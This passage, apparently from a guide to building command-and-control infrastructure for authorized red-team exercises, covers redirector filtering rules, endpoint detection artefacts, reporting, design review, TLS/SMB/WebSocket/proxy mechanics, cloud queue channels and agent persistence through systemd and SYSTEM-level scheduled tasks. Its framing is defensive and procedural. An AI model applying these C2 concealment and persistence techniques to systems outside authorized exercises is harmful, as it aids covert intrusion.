## Deep dive: Redirector request filtering with ModSecurity

Some builds add a web application firewall layer
to the redirector — most commonly ModSecurity,
the open-source module available for Apache and
nginx — to enforce the profile gate as explicit
rules and to gain its audit logging.
This chapter states when that helps and writes
the rules in ModSecurity's documented rule
language, SecRule.

### The honest case for and against

For:

- The gate becomes a set of named, individually
  testable rules with their own audit log,
  separate from the proxy rules.
- Requests that match attack patterns against
  the redirector itself — exploitation attempts
  against the web stack — can be denied and
  logged by the same layer, using the rule sets
  the project and the OWASP Core Rule Set
  publish.

Against:

- Two filtering systems — the proxy's and the
  firewall's — must agree forever; drift
  between them is a new failure class.
- The Core Rule Set is written for protecting
  applications, and its false positives against
  a C2 profile's encoded bodies are a real
  integration cost: the profile's own traffic
  must be tested against the deployed rule set,
  with exclusions written narrowly and filed.

The verdict pattern matches the chain chapter:
adopt the layer when its audit separation or
its self-protection answers a named requirement;
decline it as decoration.

### Profile-gate rules in SecRule

The following rules implement the teaching
profile's gate as ModSecurity rules on an Apache
redirector, in the documented SecRule syntax of
ModSecurity version 3 rule style as deployed
with the Apache connector.
They deny profile-path requests that fail the
agent check, and log the decision:

```apache
SecRuleEngine On
SecAuditEngine RelevantOnly
SecAuditLog /var/log/apache2/modsec-audit.log

# Requests to the profile path must carry the
# profile User-Agent; anything else is denied
# here and never proxied.
SecRule REQUEST_URI "@beginsWith /updates/" \
    "id:1001,phase:1,pass,nolog,chain"
SecRule REQUEST_HEADERS:User-Agent "!@streq ExerciseAgent/1.0" \
    "t:none,deny,status:404,log,msg:'Profile path without profile agent'"

# Request bodies are size-capped to the
# exercise's data limits by ModSecurity's
# documented body-limit directives.
SecRequestBodyLimit 1048576
SecRequestBodyLimitAction Reject
```

Reading the rules:

- `SecRule` takes a variable, an operator, and
  an action list.
  The first rule matches the profile path and
  chains to the second, which tests the header;
  the chain fires its actions — here, deny with
  a 404 and log — only when both match, which
  is the conjunction the gate needs.
- Denying with 404 rather than a firewall-flavoured
  status keeps the refusal indistinguishable
  from an ordinary missing page, the decoy
  discipline applied to the firewall's voice.
- `SecRequestBodyLimit` with
  `SecRequestBodyLimitAction Reject` enforces a
  data limit at the redirector: a request body
  above the exercise's agreed cap is refused
  before it reaches the team server, turning a
  scope limit into a mechanism.
  The build verifies the limit against real
  result posts in the lab, because body
  accounting differs across content types and
  encodings, and a limit that rejects legitimate
  results is a channel failure installed by
  hand.

### Operating the layer

- Rule changes are configuration changes: filed,
  tested with the redirector test set, reloaded
  through the same configtest gate.
- The audit log joins the log inventory with its
  own line: producer, cadence, retention.
- The OWASP Core Rule Set, where deployed, is
  pinned to a version in the build record, and
  its updates are treated as profile changes —
  a rule-set update that suddenly blocks the
  channel is a change-management failure, not
  a detection event.

## Deep dive: Detection surface — the endpoint

Network analytics nominate a host.
Endpoint telemetry decides what is true about it.
This chapter completes the detection surface with
the endpoint layer, at the same honesty standard:
what each framework family leaves, what sensors
see, and what exercises should expect.

### The universal artefacts

Whatever the framework, an agent on a host
produces a small set of unavoidable facts:

- A process exists, with an image path, a command
  line, a parent process, and a start time.
- That process, or one it spawns, opens network
  connections on the channel's rhythm.
- The agent's code and configuration exist
  somewhere: a file, a service, a scheduled task,
  a registry value, a memory region — the mix
  varies, the existence does not.
- Results and staged material pass through the
  process's memory and often through the file
  system.

Endpoint detection is the discipline of joining
these facts faster than the operator can change
their surface forms.

### Process and network joins

The highest-value endpoint analytic is also the
simplest to state: which processes make external
network connections, and is this one of them
expected to?

- Baselines per host class answer "expected":
  browsers and updaters on workstations, agents
  and services on servers, and a short, owned
  list for everything else.
- A first-seen process with egress is an event
  even when its traffic is impeccable, because
  the process itself is new — the endpoint form
  of the destination-rarity signal.
- Parentage exposes staging stories: an office
  application or a script host spawning the
  process that owns the channel is a lineage no
  legitimate updater has, and modern endpoint
  sensors record lineage by default.

### Persistence and its discontents

An agent that must survive reboots persists, and
persistence mechanisms are among the most
catalogued behaviours in detection engineering —
MITRE ATT&CK's Persistence tactic is the shared
index.
An agent that does not persist dies at the first
reboot, which the exercise may accept: many
exercise designs deliberately use
non-persistent agents, trading longevity for a
smaller artefact set and a natural end.
The design record states the choice and its
detection consequence — a reboot during the
window ending the channel is a designed outcome
in one case and an incident in the other.

### Memory and behaviour sensors

Modern endpoint platforms add behavioural layers
above artefacts:

- Memory scanning for known agent patterns and
  for the structural features of injected or
  unpacked code.
- Telemetry on the system interfaces agents use
  to act — process creation, image loads,
  scripting interfaces, and the security
  instrumentation built into the operating
  system, such as Windows' Antimalware Scan
  Interface and Event Tracing for Windows,
  which together give defenders visibility into
  script content and component behaviour that
  file scanning never had.
- Behavioural sequences: the order of actions —
  discovery commands in a burst, a process
  touching credential stores, a service
  installing itself — scored as sequences rather
  than as isolated events.

Frameworks answer with their own documented
behaviour options — sleep masking, injection
choices, spawn targets — and the honest exercise
position is the one this book has taken
throughout: those options change which features
carry the signal, and the endpoint ground truth
records the options in force so the client's
results can be interpreted against them.

### Endpoint ground truth

The pack's endpoint section lists, per agent:

- The process identity and image path as
  deployed.
- The persistence mechanism, or its deliberate
  absence.
- The parent process and delivery story, as
  approved.
- The artefacts the delivery created: files,
  services, tasks, with their names.
- The expected process-network relationship:
  which process owns connections, on what
  rhythm.

With that list, the client's endpoint findings
score cleanly: detected from artefacts,
detected from behaviour, detected only from the
network join, or missed — four different
findings with four different fixes, and the
report keeps them separate.

## Deep dive: Multi-operator coordination

Exercises with more than one operator are
coordination problems with a C2 attached.
This chapter is the coordination design.

### Roles inside the window

| Role | Owns | Never owns |
|---|---|---|
| Exercise lead | The window, the stop decision, client contact | Unilateral scope changes |
| Infrastructure operator | Builds, redirectors, domains, health | Tasking decisions |
| Tasking operators | Agent tasking inside the rules | Infrastructure changes mid-window |
| Safety observer | The stop conditions and the reconciliation | Any tasking |

One person may hold two roles in a small team;
the record names the holder of each, and the
stop authority is never held by the person whose
tasking it would stop, where the team is large
enough to separate them.

### Communications discipline

- One agreed channel for exercise coordination,
  named in the record, inside the operation's
  own access controls.
  Decisions taken elsewhere are repeated there
  or they did not happen.
- A fixed daily rhythm: reconciliation, a
  status note to the client contact where the
  model requires one, and a window plan for the
  next day.
- Incident words agreed in advance: the phrases
  that mean stop now, pause and call, and
  continue with a note — written in the rules
  of engagement, so a tired operator at 03:00
  does not have to interpret prose.
- Handover between operators is a written act:
  live agents, pending tasks, open anomalies,
  and the state of every stop condition,
  acknowledged by the incoming operator in the
  log.

### Deconfliction

- With the client's own defenders, under the
  exercise model: the owners know the window;
  the analysts' knowledge follows the model;
  the lead owns every contact that could blur
  that line.
- With other exercises: shared infrastructure
  is forbidden, but shared calendars are not —
  two operations against the same client in one
  week will detect each other and call it
  findings, unless the leads deconflict in
  advance.
- With real incidents: if the client suffers a
  genuine incident during the window, the
  exercise pauses by default and the lead
  offers the operation's records to the
  incident team.
  An exercise that continues through a real
  incident contaminates both, and the rules of
  engagement say so before either happens.

## Deep dive: The exercise report, assembled

The reporting chapter defined the chain:
Evidence, Finding, Path.
This chapter assembles a complete report skeleton
at the depth a real exercise files, so the
structure can be adopted whole.

### Report skeleton

```text
1. Exercise identification
   Operation name, rules-of-engagement reference,
   window, operators, exercise model.

2. Scope as executed
   The scope record, plus every scope change
   with its approval, in order.

3. Infrastructure as built
   The diagram, the inventory summary, the
   profile artefacts' hashes, and every
   deviation from the design with its reason.

4. Operations timeline
   Tasking at the level the model allows,
   interactive sessions, blocks observed,
   stop-condition evaluations, incidents —
   including infrastructure incidents.

5. Findings
   One per detection gap or success, each in
   Evidence -> Finding -> Path form, each with
   its measurements from the validation chapter.

6. Data accounting
   What was collected, by class, against the
   limits; what was sampled; what was refused
   or quarantined; deletion verification.

7. Teardown closure
   The inventory closed line by line, silence
   verification windows, credential revocations,
   residual-risk statement.

8. Retest plan
   Per finding: the fix, the owner, the retest
   design that would prove it.

Appendices
   Ground-truth pack as delivered.
   Log excerpts relied on, with sources.
   Detection artefacts produced or tuned.
```

### A worked finding, in full form

```text
Evidence:
Proxy logs for the window (client-supplied export,
hash recorded), team-server tasking log lines
412-468, redirector access log for the exercise
front, and the ground-truth pack section 3
(profile and timing parameters).

Finding:
The HTTPS polling channel operated against the
12 named workstations for the full window.
Proxy-based detection alerted on day 2 at the
first-seen-domain rule; the alert was triaged as
benign update traffic and closed without
escalation. Timing analytics, run retrospectively
by the client with ground truth, scored the
channel's beacon pattern at the top of the
review queue. Endpoint tooling produced no
record of the agent on 11 of 12 hosts. No
out-of-scope system was contacted; no data
limit was approached.

Path:
Traffic followed operator -> VPN -> team server
-> redirector -> proxy -> agent as diagrammed.
The detection existed; the failure was in alert
handling, not visibility or logic. The endpoint
gap traces to the agent process class being
absent from the client's process-egress
baseline. Fixes: (a) escalate first-seen-domain
alerts that coincide with regular-interval
patterns, joining the two existing rules;
(b) add the exercise's process class to the
endpoint baseline build. Retest: same channel
parameters, 6 hosts, one-day window, scored on
time-to-escalate and endpoint record presence.
```

Reading the worked finding for its discipline:

- Every claim carries its source in the Evidence
  paragraph, including the negative claims —
  "no out-of-scope contact" rests on the
  redirector and server logs, and says so by
  listing them.
- The finding separates the three failure kinds
  the reporting chapter named — visibility,
  logic, handling — and assigns the failure to
  exactly one, with the other two explicitly
  cleared.
- The path names fixes at the level an owner
  can fund and a retest can prove, and the
  retest is a controlled comparison, per the
  validation chapter.

### Findings that must never be written

- "The channel was undetectable."
  The exercise measured specific sensors over a
  specific window; the sentence claims the
  universe.
- "Teardown is complete" ahead of the silence
  windows.
  Interim states are reported as interim, with
  the date completion is expected.
- "No data was taken" where the data accounting
  shows metadata collection.
  Precision about classes is the credibility of
  the whole report.
- Any success claim about the operation that
  belongs in the findings about the defence.
  The report's subject is the client's
  detection, tested by the operation — not the
  operation's cleverness, which is not a
  deliverable.

## Deep dive: Design review — the questions that reject bad designs

The last deep dive is a review instrument: the
questions a reviewer asks of any proposed C2
design for an authorized exercise, in order,
with the answers that end the review early.
It exists so that the standards of the previous
thirty chapters can be applied by someone who
was not in the room when they were written.

### Authority questions

- Where is the signed scope, and do its targets,
  transports, operators, and window match this
  design exactly?
  A mismatch ends the review.
- Which third parties does the design touch, and
  where is each one's agreement or the owner's
  acceptance of the dependency?
- What data classes will return, in what
  volumes, under what limits?

### Channel questions

- How is the channel classified on the taxonomy
  axes, and where is the arithmetic for its
  rate, latency, and throughput?
- What single block ends it, and what does the
  design do then — in writing?
- Are the sleep, jitter model, working hours,
  and kill date derived from the stop
  conditions, or copied from defaults?

### Infrastructure questions

- Show the separation tests.
  Not the intention — the test results, from
  the target side.
- Show the inventory, generated from the build,
  and the estate diff that proves it complete.
- Where does each log go, on what cadence, and
  when was that proven end to end?
- What does the exposure self-check say today?

### Framework questions

- Why this framework, scored against the
  selection criteria from the team's own lab
  evidence?
- Show a live agent's configured interval,
  jitter, and mode, and the record they will be
  reconciled against daily.
- Show the stop instruction working, timed.

### Detection questions

- What ground truth will the defenders receive,
  when, under the exercise model — and is the
  pack already opened?
- Which measurements will the report carry, and
  are their definitions the programme's
  standard ones?
- What is the retest design for the findings
  this exercise most expects to produce?

### Lifecycle questions

- What is each asset's retirement condition,
  set today?
- What are the burn audiences and the rotation
  rules, and are any rotations pre-approved in
  the rules of engagement — or will the team be
  inventing them mid-window?
- Who owns teardown, and when was teardown last
  rehearsed on this exact build?

A design that answers all of these from its
record is ready to build.
A design that answers them from memory is a
team asking to be trusted instead of verified —
and the entire argument of this skill, from the
authorization gate to the residual-risk
statement, is that verification is the product.

## Deep dive: The TLS handshake, field by field

The TLS chapter treated fingerprints as products.
This chapter opens the handshake itself, because
operators misread captures and defenders misread
fingerprints in the same place: not knowing which
field carries which meaning.

### The TLS 1.3 handshake, as a channel sees it

The opening exchange, in order:

1. The client sends a ClientHello: its supported
   versions, a random value, cipher suites, and
   extensions — among them the server name
   indication, the application-layer protocol
   negotiation list, supported groups, signature
   algorithms, and, in TLS 1.3, the key shares
   that begin the key exchange immediately.
2. The server answers with a ServerHello choosing
   the parameters, and then sends its remaining
   handshake messages encrypted: its certificate,
   proof of possession, and a finished message.
3. The client validates and sends its finished
   message; application data follows.

Channel-relevant consequences:

- In TLS 1.3 the certificate travels encrypted,
  so a passive observer no longer learns the
  server's certificate — one visibility item the
  TLS 1.2 era provided for free.
  The SNI remains visible in the ClientHello
  unless ECH is in use, which is why name-based
  observation survived the version change.
- The ClientHello is the JA3 and JA4 input in
  full: every list the fingerprint hashes is a
  list in this message, sent before any
  encryption, by design of the negotiation.
- Application-Layer Protocol Negotiation — ALPN —
  selects the inner protocol, most visibly `h2`
  for HTTP/2 or `http/1.1`.
  A channel claiming to be a browser's web
  traffic whose ALPN offers nothing, or only
  HTTP/1.1 where the environment's browsers
  negotiate HTTP/2, differs in a field many
  profile reviews never check.
  The lab capture checklist includes it.

### TLS 1.2 differences that still matter

Much enterprise tooling still negotiates 1.2:

- The certificate is visible to passive
  observers, which made certificate-based
  infrastructure mapping a standard research
  technique of the last decade.
- Session tickets and session identifiers resume
  connections with abbreviated handshakes;
  resumed connections show different packet
  shapes, and a sensor's fingerprint coverage of
  a channel differs between its first and later
  connections — recorded in ground truth where
  the client's detection depends on handshake
  visibility.
- The cipher-suite list is longer and more
  varied, which is why 1.2 JA3 values
  discriminate more finely — and why a client
  population's move to 1.3 compresses the
  fingerprint space, a baseline change defenders
  must re-measure rather than assume.

### Server-side choices and their fingerprints

The server's handshake behaviour is set by its
software and configuration:

- Version and cipher selection order: whether
  the server imposes its own preference or
  accepts the client's first choice changes the
  ServerHello — and therefore the JA3S — for the
  same client.
- Extension behaviour: which extensions the
  server answers, including ALPN and session
  ticket support.
- Certificate selection where several names
  share an address: the SNI chooses the
  certificate, and a request with an unknown or
  absent SNI receives the default certificate —
  which is how probing tools learn what a host
  considers its default identity, and why the
  redirector's default virtual host is a
  configured, reviewed thing rather than an
  accident of installation order.

On the Apache builds of this book, the default
virtual host is the first loaded for its
address and port; on nginx, the `default_server`
marker on a listen directive names it.
Either way, the pre-live tests include an
unknown-SNI request and record what answers.

### Validation failures and what they mean

When an agent's connection fails validation, the
failure is information:

- Name mismatch: the certificate is not for the
  channel name — an issuance or redirector
  configuration error, or the connection reached
  a different service than the design intended.
- Chain failure: the issuer is untrusted by the
  client — the interception case of the egress
  chapter, or a private certificate deployed to
  a public face.
- Expiry: the calendar failure the certificate
  chapter's automation exists to prevent.

The discipline is uniform: validation is never
disabled to make a channel work on a real
target.
A build that only works with validation off is
a build whose TLS story is false, and the lab
is where that is discovered and fixed properly —
by issuing the right certificate, not by
teaching the agent to accept the wrong one.

### OCSP, revocation, and the quiet fields

- Clients vary in whether they check revocation
  at all, and how: OCSP queries to the issuer,
  stapled responses from the server, or
  browser-vendor revocation sets.
  A channel's server that staples nothing, on a
  path where the resembled class's servers
  staple routinely, differs quietly; the profile
  review notes it rather than discovering it in
  a finding.
- For teardown, revocation of a public
  certificate is available from the issuing
  authority where the operation controls the
  account; the teardown chapter already records
  that transparency history is permanent either
  way, so revocation is performed for
  correctness of the public record, not for
  erasure.

## Deep dive: SMB and named pipes, protocol depth

The peer-to-peer chapter used named pipes as a
pattern.
This chapter supplies the protocol facts the
pattern stands on, at the depth a design review
or a detection engineer needs.

### SMB dialects and negotiation

SMB has three major generations in current
environments:

- SMB 1.0, the original protocol, is disabled or
  removed by default in modern Windows versions
  and its presence on a network is itself a
  finding — Microsoft has documented its
  deprecation for years, and no exercise design
  may depend on it.
- SMB 2.x, introduced with Windows Vista-era
  systems, is the baseline dialect family most
  estates negotiate.
- SMB 3.x adds, among other things, end-to-end
  encryption of shares and improved signing.

Negotiation selects the highest dialect both
ends support.
For a named-pipe channel, the dialect decides
the transport's own protection options: whether
signing is required, whether encryption is
available per share or per session — properties
the channel inherits, as the peer chapter said,
and which the design records from the target
environment's actual policy rather than from
the protocol's possibilities.

Verification on a Windows host uses the
documented PowerShell cmdlets:

```powershell
Get-SmbServerConfiguration
Get-SmbShare
Get-SmbConnection
Get-SmbSession
```

- `Get-SmbServerConfiguration` shows, among other
  values, whether SMB1 is enabled, whether
  signing is required, and whether encryption
  is required — the host's posture in one output,
  which belongs in the egress annex's internal
  counterpart for peer designs.
- `Get-SmbConnection` and `Get-SmbSession` show
  live connections and sessions with their
  dialect and signing state — the same views a
  defender's hunt starts from, which is why the
  operator reads them first.

### The IPC$ share and pipe access

Remote named-pipe access rides the IPC$ share,
the administrative share that exposes inter-process
communication endpoints rather than files.
The access sequence, at protocol level:

1. The client authenticates to the target host
   and establishes an SMB session.
2. It connects to IPC$ as a tree connection.
3. It opens the named pipe by name, subject to
   the pipe's security descriptor and the
   session's identity.
4. Reads and writes on the handle are the
   channel.

Each step is a telemetry opportunity, and modern
Windows logging records several of them — share
access auditing, pipe-access auditing where
configured, and the endpoint sensor's own
records.
The ground truth for a peer design names which
of these the client's environment actually
collects; a peer exercise against an environment
with pipe auditing configured is a different
test from one without, and both are legitimate
when the difference is recorded in advance.

### Pipe security descriptors

A pipe's creator sets its security descriptor,
which decides who may connect.
The design rules from the peer chapter, in
mechanism terms:

- The descriptor grants the exercise's service
  identity — and, where the design needs it, the
  parent agent's identity — and no broader
  group.
  Granting the broad authenticated-users group
  makes the exercise's channel a service offered
  to the whole network, which incident response
  will describe unkindly and accurately.
- Anonymous pipe access is governed by host
  policy and is off in any sane baseline; a
  design that needs it is rejected at review.
- The pipe name is part of the descriptor's
  practical security: an unguessable name is
  not a control, but a predictable name on a
  weakly described pipe is an invitation, and
  both facts are stated together so neither is
  mistaken for the whole story.

### Enumerating pipes: the defender's view

Endpoint tooling can list a host's named pipes —
Sysinternals' PipeList is the long-documented
utility for exactly this:

```text
pipelist.exe
```

Run against exercise hosts in the lab, its
output is the baseline the defenders will
compare against: every pipe a product creates,
named and expected.
The channel's pipe joins that list as a new,
documented entry in the ground truth — and in
the client's environment, an undocumented pipe
with network reachability is a hunt result the
exercise exists to produce.

### SMB channels beyond pipes

SMB also carries ordinary file traffic, and
designs occasionally ask whether results could
move as files in a share.
The review answer follows the pattern rules:
a share is a service with its own permissions,
auditing, and residue — files persist after the
channel closes unless deleted, and deletion is
itself an audited event.
Where a design proposes it, the share is
inventoried as infrastructure, its auditing is
named as the ground-truth source, and the
teardown verifies the share's removal and the
files' accounted deletion.
In practice the pipe pattern answers the same
need with less residue, which is why it is the
one this book teaches.

## Deep dive: Cloud channel mechanics, provider by provider

The cloud chapter described the pattern.
This chapter gives the documented mechanics of
the three major queue and messaging services an
exercise is most likely to build on, because the
design numbers — message sizes, timeouts, polling
limits — come from these pages and nowhere else.
Values are the providers' documented values;
re-verify them at build time, as the sources
chapter directs.

### Amazon SQS

Amazon Simple Queue Service is the reference
queue design:

- Maximum message size: 256 KiB.
  Larger payloads travel by reference to an
  object in Amazon S3, exactly the pointer
  pattern the cloud chapter described.
- Visibility timeout: the period a received
  message stays hidden from other receivers
  while it is processed.
  Default 30 seconds; configurable from 0
  seconds to 12 hours.
  A task whose runtime can exceed the timeout
  will be delivered twice unless the consumer
  extends the timeout or the task is
  idempotent — the duplicate-delivery hazard,
  with its numbers attached.
- Long polling: a receive request may wait up
  to 20 seconds for a message.
  The wait time is set per request or per
  queue; the channel's empty-poll volume and
  latency both derive from this number.
- Retention: messages remain in the queue for a
  configurable period, from one minute to 14
  days, with a default of four days.
  Tasking left unread past retention is gone —
  the asynchronous chapter's staleness problem,
  given a hard edge.
- FIFO queues add ordering and deduplication,
  with a deduplication window of five minutes
  and throughput limits below standard queues;
  tasking designs rarely need them, and the
  design states the queue type chosen.

The audit record is AWS CloudTrail's: every
`SendMessage`, `ReceiveMessage`, and
`DeleteMessage` call attributable to the calling
identity — the ground truth the worked design
in the designs chapter was built on.

### Azure Queue Storage

Microsoft's queue service in Azure Storage:

- Maximum message size: 64 KB, smaller than
  SQS's — a design moving between providers
  re-derives its chunking from the smaller
  number.
- Visibility timeout: configurable, with a
  default of 30 seconds and a maximum of seven
  days in the service's documented model;
  messages also carry a time-to-live, seven
  days by default, after which they are
  deleted.
- There is no long polling in the SQS sense;
  clients poll, and the polling rhythm is
  therefore the agent's own, visible in the
  storage account's logs as a request pattern.
- Storage analytics and Azure Monitor provide
  the audit record, per storage account —
  which makes the storage account a ground-truth
  boundary in the inventory.

### Google Cloud Pub/Sub

Google's messaging service is publish-subscribe
rather than a simple queue:

- A topic receives published messages;
  subscriptions attached to the topic receive
  copies, and subscribers acknowledge each
  message.
- The acknowledgement deadline — the analogue
  of the visibility timeout — is configurable
  from 10 seconds to 600 seconds per
  subscription.
  Unacknowledged messages are redelivered:
  the same duplicate-delivery design constraint
  in a third vocabulary.
- Message retention for unacknowledged messages
  is up to seven days by default configuration.
- Pull subscriptions support streaming pull,
  which holds a connection open for messages —
  the low-latency option whose connection
  shape the network chapters' reasoning covers.
- Cloud Audit Logs record the administrative
  and, where enabled, data-access events; the
  exercise confirms data-access logging is on
  for the project, because administrative logs
  alone do not show message flow.

### Object storage mechanics for channels

Where the design uses storage directly:

- Amazon S3 event notifications can invoke a
  function or publish to a queue or topic when
  an object is created — the trigger that
  replaces polling in the storage chapter's
  design variant.
  The notification configuration is inventory:
  it names the bucket, the prefix, and the
  events, and teardown removes it explicitly.
- S3 object sizes are not the constraint; the
  constraints are request rates, listing
  behaviour, and versioning — a versioned
  bucket retains replaced and deleted objects,
  and the teardown chapter's explicit-version
  rule comes from this mechanic.
- Azure Blob Storage and Google Cloud Storage
  offer equivalent eventing — Event Grid and
  Cloud Storage notifications respectively —
  with their own documented payload and
  delivery semantics; a design names the one
  it uses and files its configuration the same
  way.

### Choosing among providers for an exercise

The selection follows the target estate, not
operator preference:

- The provider the in-scope workloads already
  use, because the exercise tests detection in
  the estate that exists.
- The audit surface the client actually
  collects: a perfect provider log that the
  client's pipeline does not ingest is a
  visibility gap the exercise will rediscover
  at report cost.
- The identity model the design can scope most
  narrowly: per-agent identities reaching one
  queue pair and nothing else, in whichever
  provider expresses that most directly.

### Cloud mechanics: build checklist

- [ ] Message size, visibility or ack deadline,
      retention, and polling numbers copied
      from the provider's current documentation
      into the design record.
- [ ] Duplicate delivery handled: idempotent
      tasks or timeout extension, stated.
- [ ] Data-access audit logging verified on,
      not assumed, for the exercise resources.
- [ ] Event notifications and versioning states
      recorded as inventory, with teardown
      actions named.

## Deep dive: Deploying test agents to in-scope lab systems

Between generation and operation sits deployment:
placing the agent on the named systems by the
owner's hand, in a way that can be repeated,
verified, and reversed.
This chapter covers the ordinary, documented
operating-system mechanisms an exercise uses for
its own lab and target placements.
Delivery into a target during a real access phase
is governed by the engagement's access rules and
other skills; what follows is the controlled
placement discipline that applies once systems
are named and the owner has agreed the method.

### Linux placement as a systemd service

For a Linux lab target where the design calls
for a persistent test agent, a systemd unit is
the documented, inspectable form:

```ini
[Unit]
Description=Exercise test agent
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart=/opt/exercise/agent --config /etc/exercise/agent.conf
Restart=on-failure
RestartSec=30
User=exercise-agent
NoNewPrivileges=true

[Install]
WantedBy=multi-user.target
```

Installed and verified with the standard tools:

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now exercise-agent.service
systemctl status exercise-agent.service
journalctl -u exercise-agent.service --since today
```

Why this form serves the exercise:

- The unit file is a filed artefact: it states
  the binary, the configuration, the account,
  and the restart behaviour — the agent's whole
  persistence story in twelve lines, handed to
  defenders as ground truth.
- `journalctl` gives the agent a log in the
  host's own system, which reconciliation reads
  like any other service's.
- Removal is the reverse of installation, by
  the same tooling, and verification is the
  unit's absence plus the binary's absence —
  a teardown line that can actually be checked.

### Windows placement as a scheduled task

The Windows analogue for a lab target is a
scheduled task created with the documented
`schtasks` command-line tool:

```text
schtasks /create /tn "ExerciseAgent" /tr "C:\Exercise\agent.exe --config C:\Exercise\agent.conf" /sc onstart /ru SYSTEM /rl highest
schtasks /query /tn "ExerciseAgent" /v /fo list
schtasks /run /tn "ExerciseAgent"
```

And its removal:

```text
schtasks /end /tn "ExerciseAgent"
schtasks /delete /tn "ExerciseAgent" /f
```

The same properties hold: the task definition
is exportable, reviewable ground truth; the
Task Scheduler's own logs record creation,
runs, and deletion; and teardown verifies by
query returning nothing.

Where the design instead runs the agent
interactively — an operator-launched process
for a short window — the record says so, and
the absence of any persistence artefact is
itself the documented design, per the endpoint
chapter's persistence discussion.

### Placement verification, per target

Deployment is not complete when the file lands.
Per named target, the operator verifies:

- The artefact's hash matches the generation
  record.
- The agent's first check-in appears at the
  team server with the expected identifier.
- The agent answers the harmless marker task
  the workflow prescribes.
- The stop path works — service stop, task end,
  or framework exit as the design specifies —
  tested now on the lab twin and, for the first
  live target, before any further deployment.
- The target's owner-visible state matches the
  design: service or task present under its
  exercise name, account as designed, no
  additional artefacts.

Only then is the target's inventory line marked
deployed, with the time and the deploying
operator.

### Distribution discipline

- Agents travel to targets by the operation's
  approved transfer method, recorded per target.
  Ad-hoc copies — an agent in a chat attachment,
  a personal drive, an email — break the copy
  count the listener chapter established, and
  are treated as inventory breaches when found.
- Staging material and generation outputs live
  in the operation's controlled storage between
  generation and deployment, with the same
  access list as the team server.
- A payload built for one operation is never
  carried into another.
  Cross-operation reuse imports the first
  operation's endpoints, identifiers, and
  reputation into the second — the inventory
  breach with the longest blast radius in this
  book.

## Deep dive: WebSocket protocol depth

The channel chapter introduced WebSocket as an
upgraded HTTP connection.
This chapter gives the protocol's documented
mechanics, from RFC 6455, at the depth a profile
review or a proxy investigation needs.

### The handshake, exactly

The client's opening request is an HTTP GET with:

- `Upgrade: websocket`
- `Connection: Upgrade`
- `Sec-WebSocket-Key`: a base64-encoded 16-byte
  nonce, freshly generated per handshake.
- `Sec-WebSocket-Version: 13`
- Optionally, `Sec-WebSocket-Protocol` naming a
  subprotocol the client proposes.

The server that accepts replies with status
`101 Switching Protocols`, the same Upgrade
headers, and `Sec-WebSocket-Accept`: the base64
encoding of the SHA-1 hash of the client's key
concatenated with a fixed globally unique
identifier string defined by the specification,
`258EAFA5-E914-47DA-95CA-C5AB0DC85B11`.

That computation is the handshake's only
cryptography, and it proves nothing about
identity — it exists to prove the server
understood the upgrade request, so that a
confused HTTP server cannot be tricked into
speaking WebSocket.
Channel authentication must come from the
layers around the protocol: the TLS beneath it,
headers or tokens in the handshake request, or
the framework's message-level design — and the
design record names which.

### Frames and opcodes

After the upgrade, traffic is frames.
The documented opcode set:

| Opcode | Meaning |
|---|---|
| 0x0 | Continuation of a fragmented message |
| 0x1 | Text frame |
| 0x2 | Binary frame |
| 0x8 | Connection close |
| 0x9 | Ping |
| 0xA | Pong |

Mechanics that matter to a channel:

- Masking: a client must mask every frame it
  sends, with a fresh masking key carried in
  the frame; a server must not mask.
  This asymmetry is visible to any observer of
  the unencrypted form and is a protocol
  correctness property implementations are
  tested against — a channel endpoint that
  masks in the wrong direction is announcing a
  nonstandard stack.
- Fragmentation: a message may arrive as a
  first frame plus continuations.
  Proxies and inspectors differ in whether they
  reassemble; a detection written against
  reassembled messages misses what a
  fragmenting client sends, and the lab test
  set for a WebSocket channel includes a
  fragmented case for exactly this reason.
- Control frames — close, ping, pong — may
  arrive between fragments and are limited to
  small payloads.
  The ping cadence is the keepalive the channel
  chapter flagged as an in-connection beacon;
  the RFC leaves the interval to the
  application, which makes it a profile value,
  filed with the rest.
- Close is a handshake, not a disappearance:
  a close frame carries a status code, the
  peer echoes a close, and the connection ends.
  A channel whose connections end by close
  handshake, by TCP reset, or by timeout leaves
  three different records, and the ground truth
  states the designed one.

### Subprotocols and message design

The negotiated subprotocol name is part of the
handshake and therefore part of the observable
profile: a channel that negotiates a named
subprotocol has published a string every
inspecting proxy may log.
Framework designs either use a generic or no
subprotocol — accepting that message framing is
then entirely the framework's own — or define
one and file it.
Above the frames, message design repeats the
book's general questions: text or binary,
request-response or free-form push, size
patterns, and what a message that fails
authentication looks like on the wire.

## Deep dive: Proxy protocols — HTTP CONNECT and SOCKS

Where an agent's egress crosses a proxy by
design rather than by transparent interception,
two documented protocols do the carrying.
Both belong in the egress annex's vocabulary.

### HTTP CONNECT

CONNECT is the HTTP method that asks a proxy to
open a TCP tunnel to a named host and port:

```text
CONNECT channel.example-operation.invalid:443 HTTP/1.1
Host: channel.example-operation.invalid:443
```

- A 200 response means the tunnel exists;
  everything after is the tunnelled protocol —
  for a channel, TLS, whose handshake then runs
  inside the tunnel, visible to the proxy only
  if the proxy terminates it instead under an
  inspection policy.
- The proxy's log of the CONNECT is a complete
  destination record: host, port, time, and the
  authenticated identity where the proxy
  requires authentication, which it answers with
  a 407 challenge when credentials are missing.
- The agent's proxy discovery — system settings,
  environment, or per-application configuration —
  decides whether CONNECT is used at all.
  The lab egress tests record which discovery
  the agent build in use actually performs,
  because frameworks differ and assumptions
  here are the egress chapter's most common
  failure.

### SOCKS5

SOCKS version 5, defined in RFC 1928, is the
other standard proxy protocol:

1. The client greets with its supported
   authentication methods.
2. The proxy selects one — no authentication,
   or username and password under the companion
   specification, RFC 1929.
3. The client requests a connection to an
   address given as an IPv4 address, an IPv6
   address, or a domain name — the address-type
   field distinguishes them.
4. The proxy connects and replies with the
   outcome; the tunnel then carries the
   protocol.

Design notes:

- The domain-name address type makes the proxy
  resolve the name, moving the DNS observation
  to the proxy — a visibility fact the egress
  annex records, because it changes which
  resolver logs hold the channel's names.
- SOCKS appears in exercise designs less often
  as the agent's egress and more often inside
  the operation: an operator-side tunnel into a
  target segment, established by an approved
  access method, through which tasking tools
  reach internal listeners.
  That use is an access-path component: it is
  drawn on the diagram, bound to the exercise's
  identities, and torn down with the rest.
- A SOCKS proxy the operation runs is a
  listening service with an abuse profile like
  any listener's: authenticated, bound to the
  access network, and logged.

## Deep dive: Hunting playbooks per channel family

The detection chapters built the analytics.
This chapter turns them into playbooks: for each
